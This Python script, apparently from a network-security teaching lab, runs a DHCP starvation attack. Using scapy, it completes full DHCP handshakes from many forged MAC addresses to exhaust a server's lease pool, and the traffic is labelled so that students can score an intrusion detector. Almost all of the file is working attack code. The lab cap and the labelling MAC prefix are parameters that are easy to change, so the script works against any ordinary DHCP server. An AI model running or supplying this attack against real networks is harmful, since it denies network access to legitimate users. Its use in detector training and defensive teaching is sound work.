#!/usr/bin/env python3
"""
attack.py -- DHCP starvation attack for the dhcp-starvation lab.

Floods the lab DHCP server with full DORA exchanges (DISCOVER / OFFER /
REQUEST / ACK) from many forged client hardware addresses, holding each
lease so the finite address pool is exhausted.  Once the pool is drained,
legitimate clients can no longer obtain an address.

Run as root (raw sockets):

    sudo python3 attack.py              # grab up to COUNT leases, as fast as the server allows
    sudo python3 attack.py -c 50        # override the number of forged clients
    sudo python3 attack.py --gap 0.2    # pause between forged clients (default 0)

Full DORA (not DISCOVER-only) is required: dnsmasq reserves an address on
ACK, not on OFFER, so the attack must complete the handshake to actually
hold a lease.  The Ethernet source equals the forged chaddr, as with a real
host, and the broadcast flag is set so the server's replies reach us.

The 02:aa prefix (benign clients use 02:bb) is a GROUND-TRUTH LABEL for
scoring the detector (TP/FP/TN/FN) when reading logs and pcaps.  It is NOT a
detection feature -- the detector must decide from behaviour alone (request
rate, unique/new-chaddr rate, per-window entropy, pool utilisation), so the
forged MACs carry no other tell and the packets carry no hostname.

Default cap: POOL_SIZE - BENIGN_COUNT + MARGIN, i.e. enough to drain the
addresses left after the benign baseline has leased, plus a small margin.
"""
import argparse
import os
import random
import sys
import time

from scapy.all import BOOTP, DHCP, IP, UDP, Ether, conf, mac2str, srp1

IFACE = "eth0"
ATTACK_MAC_FMT = "02:aa:aa:00:%02x:%02x"   # index -> last two octets

# Fallback defaults for running outside the parameterized lab.
POOL_SIZE = 50        # dnsmasq pool
BENIGN_COUNT = 10     # traffic_gen.py virtual clients
MARGIN = 5


def default_count():
    """Attack cap from the per-student parameters (fixlocal.sh -> lab_defaults):
    ATTACK_COUNT = POOL_SIZE - BENIGN_COUNT + margin, enough to drain the pool
    after the benign baseline.  Falls back to the built-in values if absent."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lab_defaults")
    vals = {}
    try:
        with open(path) as fh:
            for line in fh:
                line = line.strip()
                if line and not line.startswith("#") and "=" in line:
                    k, v = line.split("=", 1)
                    vals[k.strip()] = v.strip()
    except OSError:
        pass
    try:
        return int(vals["ATTACK_COUNT"])
    except (KeyError, ValueError):
        pass
    try:
        return int(vals["POOL_SIZE"]) - int(vals["BENIGN_COUNT"]) + MARGIN
    except (KeyError, ValueError):
        return POOL_SIZE - BENIGN_COUNT + MARGIN


DEFAULT_COUNT = default_count()

DHCP_OFFER = 2
DHCP_ACK = 5
DHCP_NAK = 6


def log(msg):
    print("%s %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg), flush=True)


def get_opt(pkt, name):
    for opt in pkt[DHCP].options:
        if isinstance(opt, tuple) and opt[0] == name:
            return opt[1]
    return None


def forged_mac(index):
    """Deterministic forged MAC under the 02:aa label, for reproducible runs."""
    return ATTACK_MAC_FMT % ((index >> 8) & 0xff, index & 0xff)


def grab(mac, timeout, retries):
    """Forged DORA for one client, retried a few times to absorb the scapy
    send/sniff race on fast broadcast replies.  Returns the leased IP, or None
    if the server never completed the handshake (e.g. the pool is empty)."""
    chaddr = mac2str(mac)
    base = (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67))

    for _ in range(retries + 1):
        xid = random.getrandbits(32)
        discover = base / BOOTP(chaddr=chaddr, xid=xid, flags=0x8000) / DHCP(
            options=[("message-type", "discover"), "end"])
        offer = srp1(discover, iface=IFACE, timeout=timeout, verbose=0)
        if offer is None or DHCP not in offer or get_opt(offer, "message-type") != DHCP_OFFER:
            continue   # no offer captured -> retry (missed reply, or pool empty)

        offered_ip = offer[BOOTP].yiaddr
        server_id = get_opt(offer, "server_id")
        request = base / BOOTP(chaddr=chaddr, xid=xid, flags=0x8000) / DHCP(
            options=[("message-type", "request"),
                     ("requested_addr", offered_ip),
                     ("server_id", server_id),
                     "end"])
        reply = srp1(request, iface=IFACE, timeout=timeout, verbose=0)
        if reply is not None and DHCP in reply and get_opt(reply, "message-type") == DHCP_ACK:
            return reply[BOOTP].yiaddr
        # offer seen but no ACK -> retry
    return None


def main():
    parser = argparse.ArgumentParser(description="DHCP starvation attack (capped)")
    parser.add_argument("-c", "--count", type=int, default=DEFAULT_COUNT,
                        help="forged clients to attempt (default %d = pool-benign+margin)" % DEFAULT_COUNT)
    parser.add_argument("--gap", type=float, default=0.0,
                        help="seconds between forged clients (default 0, as fast as the server allows)")
    parser.add_argument("--timeout", type=float, default=1.0,
                        help="seconds to wait for each server reply while grabbing "
                             "(default 1; on the isolated lab LAN the server offers in "
                             "milliseconds, so this only bounds the dead wait on a miss)")
    parser.add_argument("--drain-timeout", type=float, default=0.5,
                        help="offer-wait seconds once the pool looks drained (default 0.5): "
                             "after a client gets no lease, subsequent clients use this "
                             "shorter wait with no retry, so the server's silence is not "
                             "paid for at full timeout*retries each")
    parser.add_argument("--retries", type=int, default=1,
                        help="retries per forged client to absorb missed replies while "
                             "grabbing (default 1); the drain phase uses no retry")
    parser.add_argument("--drain-streak", type=int, default=3,
                        help="consecutive no-lease clients taken to mean the pool is "
                             "empty, at which point the attack stops (default 3)")
    parser.add_argument("--no-stop-when-drained", dest="stop_when_drained",
                        action="store_false",
                        help="keep attempting the full --count even after the pool drains "
                             "(default: stop once --drain-streak clients in a row fail)")
    parser.set_defaults(stop_when_drained=True)
    args = parser.parse_args()

    if not 1 <= args.count <= 65534:
        parser.error("--count out of range")

    conf.checkIPaddr = False
    log("starting DHCP starvation: %d forged clients (retries=%d)" % (args.count, args.retries))
    # The server logs every DISCOVER whether or not we win the reply race, so the
    # flood (and the pool exhaustion) does not depend on capturing each OFFER.
    captured = []
    refused = 0
    streak = 0
    drained = False   # a prior client got no lease -> pool likely empty
    for i in range(1, args.count + 1):
        mac = forged_mac(i)
        # While grabbing, give each client the full timeout and a retry so leases
        # are reliably held.  Once a client has failed, the pool is almost
        # certainly empty and the server will not offer at all, so the rest wait
        # only --drain-timeout with no retry: this keeps the attack a tight burst
        # that stops within a few seconds of exhaustion, instead of spraying sparse
        # DISCOVERs for timeout*retries per remaining client (those sparse
        # post-drain packets would otherwise label many silent windows as attack
        # and depress recall).  A success clears the flag, so a transient miss
        # mid-drain does not stick.
        if drained:
            ip = grab(mac, args.drain_timeout, 0)
        else:
            ip = grab(mac, args.timeout, args.retries)
        if ip is not None:
            captured.append(ip)
            streak = 0
            drained = False
            log("%s: grabbed %s  (%d held)" % (mac, ip, len(captured)))
        else:
            refused += 1
            streak += 1
            drained = True
            log("%s: no lease (streak %d)" % (mac, streak))
            if args.stop_when_drained and streak >= args.drain_streak:
                log("pool appears drained (%d consecutive failures); stopping" % streak)
                break
        if args.gap:
            time.sleep(args.gap)
    log("done: %d addresses held, %d failed, %d forged clients attempted"
        % (len(captured), refused, len(captured) + refused))
    return 0 if captured else 1


if __name__ == "__main__":
    sys.exit(main())
